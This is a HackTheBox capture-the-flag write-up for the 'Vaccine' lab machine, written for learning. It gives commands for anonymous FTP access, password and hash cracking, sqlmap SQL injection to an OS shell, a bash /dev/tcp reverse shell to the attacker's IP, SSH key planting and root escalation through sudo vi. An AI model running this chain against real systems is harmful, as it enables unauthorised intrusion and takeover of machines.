# Vaccine — HackTheBox Writeup

**Platform:** HackTheBox · Starting Point  
**Tier:** 2 | **Difficulty:** Very Easy | **OS:** Linux (Ubuntu 19.10)  
**Techniques:** FTP Anonymous Login · Hash Cracking · SQL Injection · Privilege Escalation (vi)  
**Tools:** nmap, ftp, zip2john, john, sqlmap, netcat, ssh, vi

---

## Overview

Vaccine is a Linux machine where the attack chain covers a wide range of techniques:
1. Anonymous FTP login to download a zip file
2. Crack the zip password with John the Ripper
3. Extract hardcoded MD5 credentials from the source code and crack them
4. Exploit SQL injection with sqlmap to get a shell
5. Find a database password in cleartext inside a PHP file
6. Privilege escalation by abusing `vi` with sudo permissions

---

## Steps

### 1. Nmap scan

```bash
nmap -sC -p 21 10.129.95.174
```

Key result:
```
PORT 21/tcp open ftp
| ftp-anon: Anonymous FTP login allowed
|_ -rwxr-xr-x 1 0 0 2533 Apr 13 2021 backup.zip
```

Port 21 (FTP) is open and allows anonymous login. A file called `backup.zip` is visible.

---

### 2. Anonymous FTP login and file download

```bash
ftp 10.129.95.174
Name: anonymous
Password: [press Enter]

ftp> get backup.zip
ftp> bye
```

---

### 3. Cracking the ZIP with John the Ripper

The zip is password-protected. I extract the hash and crack it:

**Step 1 — Extract the hash:**
```bash
zip2john backup.zip > hash.txt
```

**Step 2 — Decompress the wordlist if needed:**
```bash
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

**Step 3 — Crack the hash:**
```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# Password found: 741852963
```

**Step 4 — Extract the zip:**
```bash
unzip backup.zip
# Password: 741852963
# Files extracted: index.php, style.css
```

---

### 4. Analyzing index.php

Reading `index.php` I find hardcoded login credentials. The password is stored as an MD5 hash:

```bash
cat index.php
# if($_POST['username'] === 'admin' &&
#    md5($_POST['password']) === "2cb42f8734ea607eefed3b70af13bbd3")
```

I crack the MD5 hash:

```bash
echo "2cb42f8734ea607eefed3b70af13bbd3" > md5hash.txt
john md5hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=raw-md5
```

Credentials found:
```
Username: admin
Password: qwerty789
```

---

### 5. SQL Injection with sqlmap

I log into the web app with the found credentials, then grab the `PHPSESSID` cookie from the browser DevTools (F12 → Application → Cookies).

I use sqlmap to exploit the SQL injection in the dashboard search parameter:

```bash
sqlmap -u "http://10.129.95.174/dashboard.php?search=a" \
  --cookie="PHPSESSID=YOUR_COOKIE" \
  --os-shell --level=5 --risk=3 --dbms=PostgreSQL
```

> Important: specifying `--dbms=PostgreSQL` and increasing `--level=5 --risk=3` is essential to find the vulnerability.

---

### 6. Reverse shell and user flag

From the sqlmap os-shell I launch a more stable reverse shell.

**Terminal 1 — Netcat listener:**
```bash
nc -lvnp 4444
```

**Terminal 2 (sqlmap os-shell) — Reverse shell:**
```bash
bash -c 'bash -i >& /dev/tcp/YOUR_VPN_IP/4444 0>&1'
```

**Stabilize the shell (exact order):**
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Press CTRL+Z
stty raw -echo
fg
export TERM=xterm
```

**User flag:**
```bash
cat /var/lib/postgresql/user.txt
# USER FLAG OBTAINED ✅
```

---

### 7. Finding the postgres password

I look for the database connection password inside the web app source:

```bash
cat /var/www/html/dashboard.php
# $conn = pg_connect("host=localhost port=5432 dbname=carsdb user=postgres password=P@s5w0rd!");
```

Postgres password found: `P@s5w0rd!` ✅

---

### 8. SSH connection for a stable shell

I generate an SSH key on Kali and upload the public key to the target for a clean SSH session:

**On Kali:**
```bash
ssh-keygen   # press Enter for all prompts
cat ~/.ssh/id_ed25519.pub   # copy this value
```

**In the sqlmap os-shell:**
```bash
mkdir -p /var/lib/postgresql/.ssh
echo "YOUR_PUBLIC_KEY" > /var/lib/postgresql/.ssh/authorized_keys
chmod 600 /var/lib/postgresql/.ssh/authorized_keys
```

**Connect via SSH:**
```bash
ssh postgres@10.129.95.174
```

---

### 9. Privilege escalation with vi (root)

I check what sudo permissions the postgres user has:

```bash
sudo -l
# Password: P@s5w0rd!
# User postgres may run the following commands:
# (ALL) /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

I can run `vi` as root on a specific file — and `vi` can execute shell commands!

```bash
sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

Inside vi I escape to a root shell:
1. Press `ESC` (make sure you're in normal mode)
2. Type `:!/bin/bash`
3. Press Enter
4. Root shell obtained! ✅

**Root flag:**
```bash
cat /root/root.txt
# ROOT FLAG OBTAINED ✅
```

---

## Attack summary

| Phase | Technique | Result |
|-------|-----------|--------|
| 1 | nmap -sC | Found anonymous FTP with backup.zip |
| 2 | ftp anonymous | Downloaded backup.zip |
| 3 | zip2john + john | ZIP password: 741852963 |
| 4 | cat index.php | MD5 hash of admin password |
| 5 | john --format=raw-md5 | Admin password: qwerty789 |
| 6 | sqlmap --os-shell | Shell as postgres |
| 7 | cat dashboard.php | DB password: P@s5w0rd! |
| 8 | ssh-keygen + ssh | Stable SSH shell |
| 9 | sudo vi → :!/bin/bash | ROOT shell |

---

## Lessons learned

- **Anonymous FTP** — many FTP servers allow login with username `anonymous` and empty password. Always check during reconnaissance
- **Hardcoded credentials** — developers sometimes save passwords in cleartext in source code. Files like `config.php`, `dashboard.php` are great places to look
- **MD5 is insecure** — MD5 is considered broken for password storage because it's easily crackable with wordlists like rockyou.txt
- **SQL injection** — search parameters in URLs (`?search=`) are often vulnerable to SQLi. sqlmap automates exploitation
- **GTFOBins — vi** — vi (and vim) can be used for privilege escalation if run with sudo. The command `:!/bin/bash` spawns a shell with the process's privileges (root)
- **Stable shell via SSH** — netcat reverse shells are often unstable. When possible, use SSH for a fully interactive session

---

*Writeup by Olga · HackTheBox Starting Point Tier 2 · 2026*
